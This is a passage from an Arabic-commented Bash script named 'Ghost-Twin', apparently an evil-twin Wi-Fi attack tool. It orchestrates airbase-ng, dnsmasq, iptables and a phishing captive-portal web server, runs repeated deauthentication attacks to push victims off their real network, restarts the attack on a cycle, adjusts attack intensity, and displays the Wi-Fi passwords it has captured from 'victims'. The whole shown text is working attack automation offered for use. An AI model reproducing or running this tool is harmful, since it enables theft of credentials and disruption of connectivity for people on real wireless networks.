        log "WARNING" "لم نتمكن من إعادة المسح، ستبقى القناة كما هي ${TARGET_CHANNEL}"
    fi
}

# =============================================================================
# دالة إيقاف جميع مكونات الهجوم (بدون تنظيف كامل)
# =============================================================================

stop_all_attack_components() {
    log "INFO" "إيقاف جميع مكونات الهجوم استعداداً لإعادة التشغيل..."
    
    # قتل عمليات deauth
    for pid in "${DEAUTH_PIDS[@]}"; do
        kill -TERM $pid 2>/dev/null
    done
    DEAUTH_PIDS=()
    
    # قتل airbase-ng
    kill -TERM $AIRBASE_PID 2>/dev/null
    pkill airbase-ng
    
    # قتل dnsmasq
    kill -TERM $DNSMASQ_PID 2>/dev/null
    pkill dnsmasq
    
    # قتل خادم الويب
    kill -TERM $WEB_SERVER_PID 2>/dev/null
    pkill python3
    
    # إزالة واجهة at0 (سيتم إعادة إنشائها عند تشغيل airbase-ng)
    ifconfig at0 down 2>/dev/null
    iw dev at0 del 2>/dev/null
    
    # قتل النوافذ المرتبطة بالهجوم (لأنها ستعاد فتحها)
    kill $XTERM_AIRDUMP_PID $XTERM_MONITOR_PID $XTERM_DEAUTH1_PID $XTERM_DEAUTH2_PID $XTERM_DEAUTH3_PID $XTERM_DEAUTH4_PID 2>/dev/null
    
    sleep 3
    log "INFO" "تم إيقاف المكونات"
}

# =============================================================================
# دالة إعادة تشغيل الهجوم بالكامل بعد تحديث القناة
# =============================================================================

restart_full_attack() {
    log "INFO" "بدء دورة إعادة التشغيل الكاملة للهجوم"
    
    # 1. إيقاف المكونات
    stop_all_attack_components
    
    # 2. إعادة مسح الهدف لتحديث القناة (مع نافذة)
    rescan_target_and_update_channel
    
    # 3. إعادة تشغيل airbase-ng (والتحقق من at0)
    log "INFO" "إعادة تشغيل airbase-ng..."
    if ! start_airbase; then
        log "ERROR" "فشل إعادة تشغيل airbase-ng، سيتم تخطي الدورة"
        return 1
    fi
    
    # 4. إعادة تشغيل dnsmasq (مع التأكد من وجود at0)
    log "INFO" "إعادة تشغيل dnsmasq..."
    if ! start_dnsmasq; then
        log "ERROR" "فشل إعادة تشغيل dnsmasq"
        return 1
    fi
    
    # 5. إعادة تطبيق iptables
    setup_iptables
    
    # 6. إعادة تشغيل خادم الويب
    log "INFO" "إعادة تشغيل خادم الويب..."
    start_web_server
    
    # 7. إعادة تشغيل هجمات deauth
    log "INFO" "إعادة تشغيل هجمات deauth..."
    start_deauth
    
    # 8. إعادة فتح نوافذ المراقبة (ما عدا loot تبقى مفتوحة)
    monitor_clients_gui
    monitor_original_clients
    
    log "SUCCESS" "اكتملت دورة إعادة التشغيل، الهجوم يعمل من جديد"
}

# =============================================================================
# دورة إعادة التشغيل الدورية (كل CYCLE_INTERVAL ثانية)
# =============================================================================

cycle_restart_loop() {
    log "INFO" "بدء دورة إعادة التشغيل الدورية (كل ${CYCLE_INTERVAL} ثانية)"
    {
        while [[ "${SCRIPT_RUNNING}" == true ]]; do
            sleep $CYCLE_INTERVAL
            restart_full_attack
        done
    } &
    BACKGROUND_PIDS+=($!)
}

# =============================================================================
# CONTROL MENU
# =============================================================================

control_menu() {
    while true; do
        clear
        echo -e "${BOLD}${BLUE}════════════════════════════════════════════${NC}"
        echo -e "${BOLD}          🎮 لوحة التحكم 🎮${NC}"
        echo -e "${BOLD}${BLUE}════════════════════════════════════════════${NC}"
        echo ""
        echo -e "1. ⏱️  وقت البحث (${YELLOW}${SCAN_TIME} ثانية${NC})"
        echo -e "2. 💥 قوة الهجوم (${YELLOW}${DEAUTH_INTENSITY}${NC})"
        echo -e "3. 🔢 طرق الهجوم (${YELLOW}${DEAUTH_METHODS}/4${NC})"
        echo -e "4. 🚀 السرعة (${YELLOW}${ATTACK_SPEED}${NC})"
        echo -e "5. 📋 عرض الإعدادات"
        echo -e "6. ⚡ إعدادات الأداء (${YELLOW}الخيوط: ${HTTP_THREADS}, تحديث: ${MONITOR_REFRESH}s${NC})"
        echo -e "7. 🔄 ضبط مراقبة الاستقرار (${YELLOW}airbase:${AIRBASE_CHECK_INTERVAL}s, dnsmasq:${DNSMASQ_CHECK_INTERVAL}s, web:${WEB_CHECK_INTERVAL}s, at0:${AT0_CHECK_INTERVAL}s, iptables:${IPTABLES_CHECK_INTERVAL}s, deauth:${DEAUTH_CHECK_INTERVAL}s${NC})"
        echo -e "8. 🔁 عدد محاولات airbase (${YELLOW}${AIRBASE_RETRY_COUNT}${NC})"
        echo -e "9. ⏲️  مدة دورة إعادة التشغيل (${YELLOW}${CYCLE_INTERVAL} ثانية${NC})"
        echo -e "0. 🔙 العودة"
        echo ""
        read -p "اختر [0-9]: " control_choice
        
        case $control_choice in
            1)
                read -p "وقت البحث (5-60): " new_time
                [[ $new_time -ge 5 && $new_time -le 60 ]] && SCAN_TIME=$new_time
                ;;
            2)
                echo "1. خفيف (100)  2. متوسط (300)  3. قوي (500)  4. شديد (800)  5. متطرف (1000)"
                read -p "اختر [1-5]: " power
                case $power in 1) DEAUTH_INTENSITY=100;;2) DEAUTH_INTENSITY=300;;3) DEAUTH_INTENSITY=500;;4) DEAUTH_INTENSITY=800;;5) DEAUTH_INTENSITY=1000;;esac
                ;;
            3)
                read -p "عدد الطرق (1-4): " methods
                [[ $methods -ge 1 && $methods -le 4 ]] && DEAUTH_METHODS=$methods
                ;;
            4)
                echo "1. بطيء  2. عادي  3. سريع"
                read -p "اختر [1-3]: " speed
                case $speed in 1) ATTACK_SPEED="slow";;2) ATTACK_SPEED="normal";;3) ATTACK_SPEED="fast";;esac
                ;;
            5)
                echo -e "\n${BOLD}الإعدادات الحالية:${NC}"
                echo "وقت البحث: $SCAN_TIME ثانية"
                echo "قوة الهجوم: $DEAUTH_INTENSITY"
                echo "طرق الهجوم: $DEAUTH_METHODS/4"
                echo "السرعة: $ATTACK_SPEED"
                echo "عدد خيوط HTTP: $HTTP_THREADS"
                echo "تحديث المراقبة: $MONITOR_REFRESH ثانية"
                echo "فحص airbase-ng: كل $AIRBASE_CHECK_INTERVAL ثانية"
                echo "فحص dnsmasq: كل $DNSMASQ_CHECK_INTERVAL ثانية"
                echo "فحص خادم الويب: كل $WEB_CHECK_INTERVAL ثانية"
                echo "فحص واجهة at0: كل $AT0_CHECK_INTERVAL ثانية"
                echo "فحص iptables: كل $IPTABLES_CHECK_INTERVAL ثانية"
                echo "فحص عمليات الهجوم: كل $DEAUTH_CHECK_INTERVAL ثانية"
                echo "عدد محاولات airbase: $AIRBASE_RETRY_COUNT"
                echo "مدة دورة إعادة التشغيل: $CYCLE_INTERVAL ثانية"
                read -p "اضغط Enter..."
                ;;
            6)
                echo -e "\n${BOLD}إعدادات الأداء:${NC}"
                read -p "عدد خيوط خادم HTTP (2-10) [${HTTP_THREADS}]: " new_threads
                [[ -n "$new_threads" && $new_threads -ge 2 && $new_threads -le 10 ]] && HTTP_THREADS=$new_threads
                read -p "وقت تحديث نوافذ المراقبة (10-120 ثانية) [${MONITOR_REFRESH}]: " new_refresh
                [[ -n "$new_refresh" && $new_refresh -ge 10 && $new_refresh -le 120 ]] && MONITOR_REFRESH=$new_refresh
                ;;
            7)
                echo -e "\n${BOLD}إعدادات مراقبة الاستقرار:${NC}"
                read -p "المدة بين فحوصات airbase-ng (20-300 ثانية) [${AIRBASE_CHECK_INTERVAL}]: " new_interval
                [[ -n "$new_interval" && $new_interval -ge 20 && $new_interval -le 300 ]] && AIRBASE_CHECK_INTERVAL=$new_interval
                read -p "المدة بين فحوصات dnsmasq (20-300 ثانية) [${DNSMASQ_CHECK_INTERVAL}]: " new_dns
                [[ -n "$new_dns" && $new_dns -ge 20 && $new_dns -le 300 ]] && DNSMASQ_CHECK_INTERVAL=$new_dns
                read -p "المدة بين فحوصات خادم الويب (20-300 ثانية) [${WEB_CHECK_INTERVAL}]: " new_web
                [[ -n "$new_web" && $new_web -ge 20 && $new_web -le 300 ]] && WEB_CHECK_INTERVAL=$new_web
                read -p "المدة بين فحوصات واجهة at0 (5-60 ثانية) [${AT0_CHECK_INTERVAL}]: " new_at0
                [[ -n "$new_at0" && $new_at0 -ge 5 && $new_at0 -le 60 ]] && AT0_CHECK_INTERVAL=$new_at0
                read -p "المدة بين فحوصات iptables (30-300 ثانية) [${IPTABLES_CHECK_INTERVAL}]: " new_ipt
                [[ -n "$new_ipt" && $new_ipt -ge 30 && $new_ipt -le 300 ]] && IPTABLES_CHECK_INTERVAL=$new_ipt
                read -p "المدة بين فحوصات عمليات الهجوم (20-300 ثانية) [${DEAUTH_CHECK_INTERVAL}]: " new_deauth
                [[ -n "$new_deauth" && $new_deauth -ge 20 && $new_deauth -le 300 ]] && DEAUTH_CHECK_INTERVAL=$new_deauth
                ;;
            8)
                echo -e "\n${BOLD}عدد محاولات تشغيل airbase-ng:${NC}"
                read -p "أدخل عدد المحاولات (1-10) [${AIRBASE_RETRY_COUNT}]: " new_retry
                [[ -n "$new_retry" && $new_retry -ge 1 && $new_retry -le 10 ]] && AIRBASE_RETRY_COUNT=$new_retry
                ;;
            9)
                echo -e "\n${BOLD}مدة دورة إعادة التشغيل (بالثواني):${NC}"
                read -p "أدخل المدة (60-3600) [${CYCLE_INTERVAL}]: " new_cycle
                [[ -n "$new_cycle" && $new_cycle -ge 60 && $new_cycle -le 3600 ]] && CYCLE_INTERVAL=$new_cycle
                ;;
            0) break ;;
        esac
    done
}

# =============================================================================
# VIEW PASSWORDS
# =============================================================================

view_passwords() {
    clear
    echo -e "${BOLD}${GREEN}════════════════════════════════════════════${NC}"
    echo -e "${BOLD}           📋 كلمات المرور الملتقطة 📋${NC}"
    echo -e "${BOLD}${GREEN}════════════════════════════════════════════${NC}\n"
    if [[ -f "${LOOT_FILE}" ]]; then
        cat "${LOOT_FILE}" | python3 -m json.tool 2>/dev/null || cat "${LOOT_FILE}"
    else
        echo "لا توجد كلمات مرور بعد"
    fi
    echo -e "\n${BOLD}اضغط Enter...${NC}"
    read
}

# =============================================================================
# FIX NETWORK
# =============================================================================

fix_network() {
    echo -e "\n${YELLOW}[*] إصلاح الشبكة...${NC}"
    safe_cleanup
    echo -e "${GREEN}[✓] تم الإصلاح${NC}"
    read -p "اضغط Enter..."
}

# =============================================================================
# MAIN MENU
# =============================================================================

show_menu() {
    clear
    echo -e "${BOLD}${BLUE}╔════════════════════════════════════════════╗${NC}"
    echo -e "${BOLD}${BLUE}║     Ghost-Twin v${SCRIPT_VERSION} - Ultimate Professional  ║${NC}"
    echo -e "${BOLD}${BLUE}╚════════════════════════════════════════════╝${NC}"
    echo ""
    echo -e "  ${GREEN}1.${NC} 🚀 هجوم كامل (شبكة مفتوحة + HTTPS) مع دورة إعادة تشغيل دورية"
    echo -e "  ${GREEN}2.${NC} 💥 قطع الاتصال فقط"
    echo -e "  ${GREEN}3.${NC} 🔑 عرض كلمات المرور"
    echo -e "  ${GREEN}4.${NC} 🔧 إصلاح الشبكة"
    echo -e "  ${GREEN}5.${NC} 🎮 التحكم الكامل"
    echo -e "  ${GREEN}6.${NC} ❌ خروج"
    echo ""
    echo -e "${YELLOW}الإعدادات: بحث ${SCAN_TIME}s | هجوم ${DEAUTH_INTENSITY} | طرق ${DEAUTH_METHODS} | دورة ${CYCLE_INTERVAL}s${NC}"
    echo ""
    read -p "اختر [1-6]: " choice
    
    case $choice in
        1) attack_mode="full" ;;
        2) attack_mode="deauth" ;;
        3) view_passwords ;;
        4) fix_network ;;
        5) control_menu ;;
        6) safe_cleanup; exit 0 ;;
        *) attack_mode="full" ;;
    esac
}

# =============================================================================
# MAIN
# =============================================================================

main() {
    mkdir -p "${LOG_DIR}" "${CONFIG_DIR}" "${CERT_DIR}"
    
    if [[ $EUID -ne 0 ]]; then
        echo -e "${RED}يجب تشغيل السكريبت بصلاحيات root${NC}"
        exit 1
    fi
    
    clear
    echo -e "${GREEN}"
    cat << "EOF"
     ______ _           _    _____        _    _      
    |  ____| |         | |  / ____|      | |  (_)     
    | |__  | | ___  ___| |_| |     __   _| | ___ _ __ 
    |  __| | |/ _ \/ __| __| |     \ \ / / |/ / | '__|
    | |____| | (_) \__ \ |_| |____  \ V /|   <| | |   
    |______|_|\___/|___/\__|\_____|  \_/ |_|\_\_|_|   
    
           Ultimate Professional Edition v${SCRIPT_VERSION}
           صفحة واحدة احترافية فائقة + دورة إعادة تشغيل كل 5 دقائق
EOF
    echo -e "${NC}"
    sleep 2
    
    check_and_install_tools || exit 1
    
    choose_page
    
    while true; do
        show_menu
        
        case $attack_mode in
            "full")
                clear
                log "INFO" "بدء الهجوم الكامل مع دورة إعادة تشغيل دورية"
                
                setup_interface || continue
                choose_interface_mode
                scan_networks || continue
                
                if start_airbase; then
                    if start_dnsmasq; then
                        setup_iptables
                        start_web_server
                        start_deauth
                        monitor_victims
                        monitor_airbase
                        monitor_dnsmasq
                        monitor_web_server
                        monitor_at0_interface
                        monitor_iptables
                        monitor_deauth
                        
                        # فتح نوافذ المراقبة
                        monitor_clients_gui
                        monitor_original_clients
                        start_loot_window
                        
                        # بدء دورة إعادة التشغيل الدورية
                        cycle_restart_loop
                        
                        log "SUCCESS" "✅ الهجوم يعمل - في انتظار الضحايا..."
                        echo -e "\n${YELLOW}📢 الشبكة: ${TARGET_ESSID} (بدون كلمة مرور)${NC}"
                        echo -e "${YELLOW}🌐 رابط HTTPS: https://captive.portal.local/${NC}"
                        echo -e "${YELLOW}🌐 رابط HTTP: http://192.168.1.1/${NC}"
                        echo -e "\n${YELLOW}👥 عدد الضحايا المتصلين: ${BOLD}0${NC} (سيتم التحديث تلقائياً)"
                        echo -e "\n${YELLOW}⏸️  اضغط Ctrl+C للإيقاف${NC}\n"
                        
                        while [[ "${SCRIPT_RUNNING}" == true ]]; do
                            sleep 2
                        done
                    else
                        log "ERROR" "فشل تشغيل dnsmasq"
                        sleep 3
                    fi
                else
                    log "ERROR" "فشل تشغيل airbase-ng"
                    sleep 3
                fi
                ;;
                
            "deauth")
                clear
                log "INFO" "بدء هجوم قطع الاتصال فقط"
                
                setup_interface || continue
                choose_interface_mode
                scan_networks || continue
                
                start_deauth
                monitor_deauth
                
                # نافذة لمراقبة الشبكة الأصلية
                monitor_original_clients
                
                # دورة بسيطة لتحديث القناة
                {
                    while [[ "${SCRIPT_RUNNING}" == true ]]; do
                        sleep $CYCLE_INTERVAL
                        log "INFO" "إعادة مسح الهدف لتحديث القناة (هجوم deauth فقط)"
                        rescan_target_and_update_channel
                        iwconfig "${MONITOR_INTERFACE}" channel "${TARGET_CHANNEL}"
                        if [[ -n "$SECOND_MONITOR_INTERFACE" ]]; then
                            iwconfig "$SECOND_MONITOR_INTERFACE" channel "${TARGET_CHANNEL}"
                        fi
                    done
                } &
                BACKGROUND_PIDS+=($!)
                
                echo -e "\n${YELLOW}⏸️  اضغط Ctrl+C للإيقاف${NC}\n"
                while [[ "${SCRIPT_RUNNING}" == true ]]; do
                    sleep 2
                done
                ;;
        esac
    done
}

main "$@"